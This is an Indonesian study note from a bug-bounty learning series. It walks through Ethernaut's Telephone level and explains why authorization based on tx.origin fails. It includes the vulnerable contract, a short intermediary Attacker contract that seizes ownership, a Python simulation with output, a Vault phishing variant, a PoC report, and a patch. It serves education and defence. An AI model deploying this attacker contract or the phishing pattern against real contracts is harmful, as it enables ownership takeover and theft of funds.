# Bounty-Security — Hari 1, Ronde 2 — Lesson 06

- **ID:** 6
- **Jalur:** Smart Contract & Web3
- **Topik:** `tx.origin` vs `msg.sender` — Ethernaut Level 4 Telephone (phishing lewat kontrak perantara)
- **Tanggal studi:** 2026-11-22
- **Ronde:** 2 dari 3 (target: Mahir setelah 3 ronde dengan latihan/kuis baru)
- **Status:** Ronde 2 selesai — bisa dijelaskan ulang + dibuktikan lewat simulasi lokal
- **Aturan keras yang dipatuhi:** web3 hanya simulasi/fork/testnet lokal. TIDAK ADA
  transaksi mainnet, TIDAK ADA private key, TIDAK ADA test terhadap kontrak
  orang lain. Ethernaut TIDAK dimainkan di browser/wallet — level ini
  dikerjakan sebagai simulasi lokal atas logika yang sama persis.

---

## 0. Koreksi jujur terhadap brief ronde 2 (penting)

Brief ronde 2 menulis: "kontrak Telephone.sol (fungsi changeOwner dengan cek
`tx.origin == owner`)". Itu **bukan** kode asli Ethernaut Telephone. Kode asli
(level author Kyle Riley, diverifikasi dari 4 walkthrough di bawah) adalah:

```solidity
function changeOwner(address _owner) public {
    if (tx.origin != msg.sender) {
        owner = _owner;
    }
}
```

— cek **ketidaksamaan** `tx.origin != msg.sender`, bukan perbandingan dengan
`owner`. Bentuk `require(tx.origin == owner)` adalah **varian lain** dari pola
yang sama dan dipakai di **kuis ronde 2 ini (kontrak Vault)** — bukan di
Telephone. Kedua bentuk gagal karena akar yang sama (`tx.origin` tidak berubah
di sepanjang rantai call), jadi lab ini memodelkan **keduanya**: Telephone
asli di Skenario A–C, varian Vault `tx.origin == owner` di Skenario D.
File `Telephone.sol` memakai kode asli Ethernaut; perbedaannya dicatat
eksplisit di header file itu juga, supaya tidak ada yang mengira bentuk
`== owner` adalah kode Ethernaut.

---

## 1. Riset dari sumber nyata di web (dibaca 2026-11-22)

| # | Sumber | URL |
|---|--------|-----|
| 1 | Solidity docs — Units and Globally Available Variables (`tx.origin`: sender of the transaction, full call chain; `msg.sender`: sender of the message, current call; nilai `msg.*` bisa berubah tiap external call) | https://docs.soliditylang.org/en/v0.8.8/units-and-global-variables.html |
| 2 | Solidity docs — Security Considerations ("Never use `tx.origin` for authorization") | https://docs.soliditylang.org/en/breaking/security-considerations.html |
| 3 | Ethernaut Challenge #4 — Telephone (dev.to stermi): kode asli, Skenario A/B, solusi `Exploiter` | https://dev.to/stermi/ethernaut-challenge-4-solution-telephone-33bp |
| 4 | Ethernaut Solution — Tellico's Blog: kode asli `pragma ^0.6.0` + `TelephoneAttack` | https://blog.tellico.fun/posts/2022-07-08-ethernaut/ |
| 5 | Ethernaut Hacks Level 4: Telephone (forem nvnx): `IntermediateContract` + penjelasan `tx.origin != msg.sender` | https://forem.com/nvnx/ethernaut-hacks-level-4-telephone-1la1 |
| 6 | Ethernaut Lvl 4: Telephone (pacelliv): solusi `Attacker.attack()` + kesimpulan "checking `msg.sender` against the `owner`" | https://practicaldev-herokuapp-com.freetls.fastly.net/pacelliv/ethernaut-lvl-4-telephone-14b |
| 7 | Ronde 1 lesson ini (Fallback + reentrancy + `msg.sender` bukan temanmu) | `lesson-06-web3-ronde-1.md` |

### 1.1 Dua definisi yang harus dihafal (Solidity docs)

- **`tx.origin` (`address`): sender of the transaction (full call chain)** —
  alamat EOA yang menandatangani transaksi. Hanya EOA yang bisa memulai
  transaksi, jadi `tx.origin` selalu EOA, dan nilainya **tetap sama di semua
  frame** dalam satu transaksi, berapa pun panjang rantai call-nya.
- **`msg.sender` (`address`): sender of the message (current call)** —
  pemanggil langsung dari fungsi yang sedang berjalan. Bisa EOA **atau
  kontrak**, dan nilainya **berubah pada setiap external function call**.
  Docs: "The values of all members of `msg`, including `msg.sender` and
  `msg.value`, can change for every external function call."

Dua skenario kanonis (dari walkthrough stermi), dengan Alice = EOA:

- **Skenario A — Alice memanggil `Telephone.changeOwner(Bob)` langsung:**
  di dalam `changeOwner`, `tx.origin` = Alice, `msg.sender` = Alice →
  `tx.origin != msg.sender` = false → owner tidak berubah.
- **Skenario B — Alice memanggil `Forwarder.forward(...)` yang memanggil
  `Telephone.changeOwner(Bob)`:** di dalam `Forwarder`, `tx.origin` =
  `msg.sender` = Alice; di dalam `changeOwner`, `tx.origin` = Alice tapi
  `msg.sender` = alamat `Forwarder` → `tx.origin != msg.sender` = true →
  owner berubah menjadi Bob — alamat **arbitrer** dari parameter, tanpa
  satu pun cek terhadap owner lama.

### 1.2 Mengapa cek `tx.origin` gagal — dua bentuk, satu akar

| Bentuk cek | Niat penulis | Mengapa gagal |
|---|---|---|
| Ethernaut: `if (tx.origin != msg.sender) { owner = _owner; }` | "Hanya izinkan perubahan owner bila datang lewat kontrak (??)" — logika ini sendiri sudah terbalik: ia justru **membuka** perubahan owner bagi siapa pun yang memakai perantara, dan **menutupnya** bagi owner yang memanggil langsung | Penyerang tinggal deploy satu kontrak perantara (biaya sekali deploy, tanpa modal lain) dan memanggil lewat situ; kondisi terpenuhi otomatis |
| Vault (kuis): `require(tx.origin == owner)` di `withdraw()` | "Hanya owner yang boleh menarik" | `tx.origin` tetap owner walau owner **dipancing** memanggil kontrak jahat dulu; cek ini tidak bisa membedakan "owner memanggil langsung" dari "owner memanggil kontrak jahat yang meneruskan panggilan" |

Akar yang sama: **`tx.origin` menjawab "siapa yang memulai transaksi",
bukan "siapa yang memanggil fungsi ini".** Otorisasi harus menjawab
pertanyaan kedua — dan itu `msg.sender`. Solidity docs melarang pola ini
secara eksplisit: *"Never use `tx.origin` for authorization."*

### 1.3 Solusi kanonis Ethernaut (satu kontrak perantara)

Dari keempat walkthrough, polanya identik — satu fungsi, tanpa
`receive()`/`fallback`, karena ini bukan reentrancy:

```solidity
interface ITelephone { function changeOwner(address _owner) external; }
contract Attacker {
    function attack(address _victim) external {
        ITelephone(_victim).changeOwner(msg.sender);
    }
}
```

Deploy `Attacker`, panggil `attack(alamatTelephone)` dari EOA penyerang →
`owner` menjadi alamat EOA penyerang. Tidak butuh private key owner, tidak
butuh dana di kontrak, tidak butuh interaksi korban sama sekali — berbeda
dengan varian Vault di kuis, yang butuh **satu klik korban** (phishing:
korban dibujuk memanggil fungsi di kontrak jahat — mis. "klaim hadiah",
"minta tanda tangan", atau dApp palsu).

### 1.4 Hubungan dengan Ronde 1

- Ronde 1: `msg.sender` **bisa berupa kontrak jahat** (reentrancy) dan
  `onlyOwner` sia-sia bila ada jalur lain yang menulis `owner` (Fallback /
  `setOwner` tanpa kontrol).
- Ronde 2: kebalikannya — `tx.origin` **terlihat** seperti identitas owner
  yang aman, padahal ia justru bisa "dipinjam" lewat kontrak perantara.
  Pelajaran gabungannya: **otorisasi = `msg.sender` dibandingkan dengan
  state yang dijaga, dan setiap penulisan state sensitif harus dijaga.**
  `tx.origin` tidak pernah menjadi jawaban otorisasi.

---

## 2. Konsep inti (yang bisa dijelaskan ulang)

1. **`tx.origin` = penanda tangan awal, konstan sepanjang transaksi.**
   `msg.sender` = pemanggil langsung, berubah tiap external call.
2. **Satu kontrak perantara cukup untuk memalsukan `tx.origin`-check.**
   Tidak ada biaya selain deploy; tidak ada interaksi korban (Telephone),
   atau satu klik korban (varian Vault/phishing).
3. **Patch-nya satu baris + disiplin:** ganti otorisasi ke
   `require(msg.sender == owner)` (atau modifier `onlyOwner`), dan jangan
   pernah lagi memakai `tx.origin` untuk otorisasi. Untuk transfer
   kepemilikan yang aman, pakai two-step transfer (OpenZeppelin
   `Ownable2Step`): `transferOwnership` + `acceptOwnership`, supaya salah
   ketik alamat tidak mengunci kontrak selamanya.
4. **Efek samping patch yang benar:** setelah patch, owner yang memanggil
   lewat kontrak perantara / smart-contract wallet juga akan ditolak —
   itu harga yang benar, bukan bug: otorisasi berdasarkan pemanggil
   langsung.
5. **Panggilan langsung penyerang TIDAK berhasil, sebelum maupun sesudah
   patch** — di Telephone asli karena `tx.origin == msg.sender`, sesudah
   patch karena `msg.sender != owner`. Ini kontrol penting: penyerang
   tidak bisa menang tanpa perantara (Telephone) atau tanpa memancing
   korban (Vault).

## 3. Prasyarat

- Ronde 1 lesson ini (EVM/storage, `msg.sender`, CEI, `onlyOwner`).
- Memahami external call membuat frame baru dengan `msg.sender` baru.
- Tidak butuh: private key, wallet, dana kripto, akses mainnet/testnet,
  akun Ethernaut.

## 4. Lab nyata — `lab-06/`

File lab (baru di ronde 2): [lab-06/Telephone.sol](sandbox:/workspace/brio-belajar/bounty-security/2026-11-22/lab-06/Telephone.sol),
[lab-06/Attacker.sol](sandbox:/workspace/brio-belajar/bounty-security/2026-11-22/lab-06/Attacker.sol),
[lab-06/simulate_telephone.py](sandbox:/workspace/brio-belajar/bounty-security/2026-11-22/lab-06/simulate_telephone.py),
[lab-06/simulate-telephone-output.txt](sandbox:/workspace/brio-belajar/bounty-security/2026-11-22/lab-06/simulate-telephone-output.txt).
File ronde 1 (`VulnerableBank.sol`, `simulate.py`, `audit.md`) tidak diubah.

### 4.1 Kontrak — `Telephone.sol` + `Attacker.sol`

`Telephone.sol` adalah reproduksi kode asli Ethernaut (pragma `^0.8.20`,
semantik `tx.origin`/`msg.sender` sama dengan `^0.6.0` aslinya):
`owner` di-set di constructor dari `msg.sender`; satu-satunya fungsi yang
menulis `owner` adalah `changeOwner`, dengan cek `if (tx.origin !=
msg.sender) { owner = _owner; }` — tanpa cek terhadap owner lama dan tanpa
batas siapa `_owner` itu.

`Attacker.sol` adalah solusi kanonis: satu interface `ITelephone` + satu
fungsi `attack(address _telephone)` yang memanggil
`changeOwner(msg.sender)`. Tidak ada `receive()`/`fallback` — serangan ini
bukan reentrancy.

### 4.2 Batasan jujur soal toolchain (diulang dari ronde 1, masih berlaku)

**`solc` dan `forge` TIDAK tersedia di VM ini** (dicek lagi 2026-11-22:
`which forge solc` kosong; hanya `python3` 3.12.3). Ethernaut juga butuh
browser + wallet (MetaMask), yang tidak dipakai di sini. Karena itu level
ini **TIDAK dimainkan di ethernaut.openzeppelin.com** dan kontrak
**belum dikompilasi / belum dieksekusi di EVM**. PoC-nya adalah
**simulasi Python atas logika kontrak** — `simulate_telephone.py`
memodelkan semantik EVM baris demi baris: `tx.origin` konstan sepanjang
rantai, `msg.sender` berubah tiap external call. Ini bukti atas LOGIKA,
bukan atas bytecode. Langkah lanjutan bila ada toolchain: `solc` +
Foundry test (`forge test` dengan kontrak `Attacker`, di fork lokal),
tanpa menyentuh jaringan apa pun.

### 4.3 Simulasi — `simulate_telephone.py` (4 skenario)

- **A — Kontrol:** penyerang EOA memanggil `changeOwner` langsung →
  `tx.origin == msg.sender` → kondisi false → owner tetap.
- **B — Serangan:** EOA penyerang → `Attacker.attack()` →
  `Telephone.changeOwner` → owner berpindah ke penyerang.
- **C — Patch:** `TelephoneFixed` dengan `require(msg.sender == owner)`:
  C1 serangan via perantara gagal, C2 panggilan langsung penyerang gagal,
  C3 owner sah tetap bisa ganti owner langsung.
- **D — Kuis (varian Vault):** `Vault.withdraw()` memakai
  `require(tx.origin == owner)`; owner dibujuk memanggil
  `Malicious.doSomething()`, yang meneruskan ke `withdraw()` → 100 ETH
  terkuras.

### 4.4 Output asli simulasi (`python3 simulate_telephone.py`, exit 0)

```
======================================================================
SKENARIO A — KONTROL: penyerang panggil changeOwner LANGSUNG
======================================================================
  owner awal: 0xOWNER...a1
  Penyerang (EOA) memanggil Telephone.changeOwner(attacker):
    [hop: EOA penyerang -> Telephone] satu call, tx.origin == msg.sender == EOA penyerang
    [di dalam Telephone.changeOwner] tx.origin=0xATTACKER...b2 | msg.sender=0xATTACKER...b2
      cek: tx.origin (0xATTACKER...b2) != msg.sender (0xATTACKER...b2) ? False
      -> KONDISI FALSE: owner tetap 0xOWNER...a1 (tidak ada perubahan, tidak revert)

  HASIL: owner = 0xOWNER...a1 (berubah? False)
  => TERBUKTI: panggilan langsung GAGAL — persis seperti di Ethernaut: tx.origin == msg.sender membuat kondisi false.

======================================================================
SKENARIO B — SERANGAN: EOA -> Attacker -> Telephone
======================================================================
  owner awal: 0xOWNER...a1
  Penyerang (EOA) memanggil Attacker.attack(telephone):
    [di dalam Attacker.attack] tx.origin=0xATTACKER...b2 | msg.sender=0xATTACKER...b2
      Attacker meneruskan: telephone.changeOwner(msg.sender=0xATTACKER...b2)
    [hop: Attacker -> Telephone] message call baru: tx.origin tetap, msg.sender = alamat Attacker
    [di dalam Telephone.changeOwner] tx.origin=0xATTACKER...b2 | msg.sender=0xATTACKER_CT...c3
      cek: tx.origin (0xATTACKER...b2) != msg.sender (0xATTACKER_CT...c3) ? True
      -> KONDISI TRUE: owner 0xOWNER...a1 -> 0xATTACKER...b2

  HASIL: owner = 0xATTACKER...b2 (berubah? True)
  => TERBUKTI: kepemilikan BERPINDAH ke penyerang. Satu kontrak perantara cukup — tanpa private key owner, tanpa modal, satu transaksi.
```

Output lengkap (Skenario C–D + ringkasan) tersimpan di
`lab-06/simulate-telephone-output.txt`; intinya:

```
SKENARIO C — PATCH: require(msg.sender == owner)
  C1 — serangan via perantara: REVERT, owner tetap 0xOWNER...a1 — GAGAL.
  C2 — penyerang panggil changeOwner LANGSUNG: REVERT, owner tetap — GAGAL.
  C3 — owner sah ganti owner langsung: LOLOS, owner -> 0xOWNER_BARU...e5.
  => TERBUKTI: patch menutup serangan via perantara MAUPUN langsung, tanpa merusak fungsi sah.

SKENARIO D — KUIS RONDE 2 (varian Vault): require(tx.origin == owner)
    [di dalam Vault.withdraw()] tx.origin=0xOWNER...a1 | msg.sender=0xMALICIOUS...f6
      cek: require(tx.origin == owner) ? True
      -> LOLOS: 100 ETH dikirim ke 0xATTACKER...b2; vault kini 0 ETH
  => TERBUKTI (jawaban kuis: opsi 1): dana Vault BERHASIL dicuri.

SEMUA SKENARIO SELESAI — 4/4 assertion lolos.
```

### 4.5 Jurnal — tabel 3 baris perbandingan `tx.origin`/`msg.sender` per hop (Skenario B)

| Hop | `tx.origin` | `msg.sender` | Keterangan |
|-----|-------------|--------------|------------|
| (a) EOA penyerang → `Attacker.attack()` | `0xATTACKER...b2` | `0xATTACKER...b2` | Sama — EOA memanggil kontraknya sendiri |
| (b) `Attacker` → `Telephone.changeOwner()` | `0xATTACKER...b2` | `0xATTACKER_CT...c3` | `tx.origin` tetap; `msg.sender` berubah jadi alamat kontrak Attacker |
| (c) Di dalam `changeOwner` | `0xATTACKER...b2` | `0xATTACKER_CT...c3` | Cek `tx.origin != msg.sender` = **True** → `owner = _owner` (penyerang) |

### 4.6 PoC singkat (untuk laporan bounty)

> **Judul:** `tx.origin` used for authorization in `Telephone.changeOwner`
> allows arbitrary ownership takeover.
> **Langkah:** (1) Deploy `Attacker.sol`. (2) Dari EOA penyerang, panggil
> `Attacker.attack(alamatTelephone)`. (3) `Telephone.owner()` kini
> mengembalikan alamat EOA penyerang. **End-effect:** kepemilikan penuh
> kontrak berpindah tanpa private key owner dan tanpa interaksi korban.
> **Bukti:** simulasi lokal `simulate_telephone.py` Skenario B (4/4 assertion
> lolos); di EVM, Foundry test yang sama dengan kontrak `Attacker` adalah
> PoC yang bisa direproduksi. **Fix:** `require(msg.sender == owner)` /
> modifier `onlyOwner` (terbukti menutup serangan di Skenario C, termasuk
> panggilan langsung penyerang); idealnya `Ownable2Step` untuk transfer
> kepemilikan.

### 4.7 Patch (kode)

```solidity
// SEBELUM (rentan):
function changeOwner(address _owner) public {
    if (tx.origin != msg.sender) {
        owner = _owner;
    }
}

// SESUDAH (diperbaiki):
function changeOwner(address _owner) public {
    require(msg.sender == owner, "bukan owner");
    require(_owner != address(0), "owner nol");
    owner = _owner;
}
// Lebih baik lagi: OpenZeppelin Ownable2Step (transfer + accept),
// supaya owner tidak bisa terkunci karena salah ketik alamat.
```

### 4.8 Varian serangan yang TIDAK akan berhasil setelah patch

**Penyerang memanggil `changeOwner` secara langsung** (Skenario C2):
EOA penyerang memanggil `TelephoneFixed.changeOwner(attacker)` — di dalam
fungsi, `msg.sender` = alamat penyerang ≠ `owner`, sehingga
`require(msg.sender == owner)` revert dan owner tetap. Serangan via
perantara (C1) juga gagal dengan alasan yang sama (`msg.sender` = alamat
kontrak Attacker ≠ `owner`). Setelah patch, satu-satunya panggilan yang
lolos adalah dari `owner` sendiri secara langsung (C3).

### 4.9 Hasil lab — yang terbukti

| Klaim | Bukti |
|---|---|
| Panggilan langsung penyerang gagal mengubah owner | Skenario A: kondisi false, owner tetap `0xOWNER...a1` |
| Satu kontrak perantara memindahkan kepemilikan | Skenario B: owner `0xOWNER...a1` → `0xATTACKER...b2`, tanpa private key/modal/interaksi korban |
| `tx.origin` konstan, `msg.sender` berubah tiap call | Tabel 3 hop di §4.5, dilacak per frame di output simulasi |
| Patch `msg.sender == owner` menutup serangan | Skenario C1 (via perantara) + C2 (langsung) gagal; C3 owner sah tetap bisa |
| Varian Vault `tx.origin == owner` bisa dicuri lewat phishing | Skenario D: 100 ETH terkuras setelah owner memanggil kontrak jahat |
| 4/4 assertion lolos, exit 0 | Output `simulate_telephone.py` di atas |

---

## 5. Dampak realistis bila pola ini ada di kontrak nyata yang in-scope

- **Takeover owner = Critical (Immunefi V2.3, "direct theft of user funds"
  / pengambilalihan kontrol penuh).** Owner biasanya memegang
  `withdrawAll`, `pause`, `setFee`, upgrade (proxy admin), atau
  pencetakan token — sekali owner berpindah, seluruh dana dan parameter
  kontrak berada di tangan penyerang. Pada varian Vault, dampaknya
  langsung: seluruh saldo vault (di simulasi 100 ETH) pindah ke penyerang
  setelah **satu klik korban** — dan klik itu bisa dikemas sebagai apa
  saja: tombol "klaim airdrop", "minta tanda tangan", atau dApp palsu
  yang terlihat sah.
- **Prasyarat penyerang nyaris nol (Telephone):** satu deploy kontrak
  perantara, satu transaksi, tanpa modal, tanpa interaksi korban. Pada
  varian Vault prasyaratnya satu interaksi korban — inilah yang membuat
  pola ini berbahaya di dunia nyata: ia mengubah phishing biasa (yang
  biasanya butuh korban menandatangani transfer) menjadi pencurian
  **tanpa korban menandatangani apa pun yang berhubungan dengan vault**.
- **Kenapa ini penting untuk pemula:** bug ini ditemukan hanya dengan
  membaca **satu baris** (`if (tx.origin != msg.sender)`) dan bertanya
  "nilai apa yang berubah di tiap call?" — tidak butuh tool canggih.
  Sebaliknya, pola ini juga yang paling mudah lolos dari pengujian biasa:
  pengujian dengan EOA langsung (Skenario A) justru menunjukkan fungsi
  "aman" (owner tidak berubah) — persis jebakan yang dirancang level
  Ethernaut ini.
- **Batasan scope:** temuan seperti ini hanya boleh dilaporkan pada
  program yang asetnya in-scope dan mengizinkan (Immunefi: testing hanya
  di local-fork, dilarang menguji kontrak yang ter-deploy di mainnet /
  testnet publik). Di luar itu, hanya lab/fork lokal milik sendiri.

## 6. Bagaimana triager memvalidasi temuan seperti ini

1. **Reproduksibilitas dulu.** PoC harus berjalan (di Immunefi: di mainnet
   fork dekat blok submit) dan menunjukkan end-effect pada aset in-scope —
   di sini `owner()` berubah / saldo vault berpindah. "Explanations and
   statements are not accepted as PoC and code is required."
2. **Cek prasyarat realistis.** Telephone: tanpa interaksi korban =
   prasyarat nol, severity penuh. Vault: butuh satu klik korban — triager
   menilai apakah umpan itu realistis (dApp palsu, tombol klaim) dan
   apakah program menghitung phishing sebagai prasyarat yang menurunkan
   severity atau tidak.
3. **Cek severity terhadap matriks V2.3.** Takeover owner / pencurian
   langsung dana pengguna = Critical; besarnya dana yang berisiko saat
   submit ikut menentukan (reward Critical umumnya 10% dana terdampak,
   maks program).
4. **Cek duplikat dan kelayakan.** Apakah `tx.origin` benar-benar dipakai
   di production saat submit, dan apakah temuan sudah dilaporkan orang lain?
5. **Perbaikan yang disarankan ikut dinilai.** Laporan yang baik menyertakan
   fix konkret (`msg.sender == owner` / `onlyOwner`, plus `Ownable2Step`)
   dan menunjukkan fix itu menutup **kedua** jalur (perantara dan
   langsung) — seperti Skenario C di lab ini.

## 7. Kuis Space (terverifikasi lewat simulasi)

**Pertanyaan:** Kontrak Vault `withdraw()` memakai
`require(tx.origin == owner)`; penyerang membujuk owner memanggil satu
fungsi di kontrak jahat, lalu kontrak jahat memanggil `withdraw()`. Apa
yang terjadi?

- 0 = (pengecoh — tidak dipakai di verifikasi ini)
- **1 = Dana Vault berhasil dicuri, karena `tx.origin` tetap owner di
  seluruh rantai panggilan, meskipun `msg.sender` di Vault adalah kontrak
  penyerang.**
- 2 = (pengecoh)
- 3 = (pengecoh)

**Jawaban benar: opsi 1 — dana Vault berhasil dicuri.**

**Verifikasi:** Skenario D `simulate_telephone.py` memodelkan persis
rangkaian ini — owner (EOA) memanggil `Malicious.doSomething()`, kontrak
jahat memanggil `Vault.withdraw()`: di dalam `withdraw()`,
`tx.origin = 0xOWNER...a1` (tetap owner) sedangkan `msg.sender =
0xMALICIOUS...f6` (kontrak penyerang), `require(tx.origin == owner)`
lolos, dan 100 ETH terkirim ke penyerang; vault menjadi 0 ETH. Assertion
lolos, exit 0. Cek `tx.origin` tidak bisa membedakan "owner memanggil
langsung" dari "owner dipancing memanggil kontrak jahat".

## 8. Jurnal — yang saya pelajari hari ini

- **Konsep:** `tx.origin` adalah penanda tangan awal transaksi dan konstan
  sepanjang rantai call; `msg.sender` adalah pemanggil langsung dan berubah
  tiap external call. Otorisasi harus memakai `msg.sender`, tidak pernah
  `tx.origin` (Solidity docs melarangnya eksplisit).
- **Prasyarat:** Ronde 1 (EVM/storage, `msg.sender`, `onlyOwner`) +
  pemahaman bahwa external call membuat frame baru.
- **Dampak realistis:** takeover owner tanpa modal/interaksi korban
  (Telephone) atau dengan satu klik korban (Vault) — kelas Critical di
  Immunefi V2.3; pola ini mengubah phishing biasa menjadi pencurian tanpa
  korban menandatangani transfer ke vault.
- **Validasi triager:** PoC yang bisa direproduksi (fork lokal), end-effect
  pada aset in-scope, prasyarat realistis, severity dari matriks V2.3, cek
  duplikat/kelayakan, dan fix yang menutup semua jalur.
- **Koreksi yang saya buat:** brief menulis cek Telephone sebagai
  `tx.origin == owner`; kode asli Ethernaut adalah `tx.origin !=
  msg.sender` — saya pakai kode asli di lab dan memodelkan bentuk
  `== owner` secara terpisah sebagai varian Vault di kuis (Skenario D),
  supaya tidak ada yang salah kutip.
- **Yang belum dilakukan (jujur):** kontrak belum dikompilasi/dieksekusi
  di EVM karena solc/forge tidak tersedia di VM ini, dan level Ethernaut
  tidak dimainkan di browser/wallet — PoC berupa simulasi Python atas
  logika yang sama persis. Ronde 3: ulangi dengan Foundry (`forge test` +
  kontrak Attacker) bila toolchain tersedia, atau lanjut ke Ethernaut
  level berikutnya (Token / Delegate) dengan pola simulasi yang sama.
- **Kalimat yang akan saya ingat:** "`tx.origin` menjawab siapa yang
  memulai transaksi — bukan siapa yang memanggil fungsimu. Jangan pernah
  pakai jawaban pertanyaan yang salah untuk otorisasi."
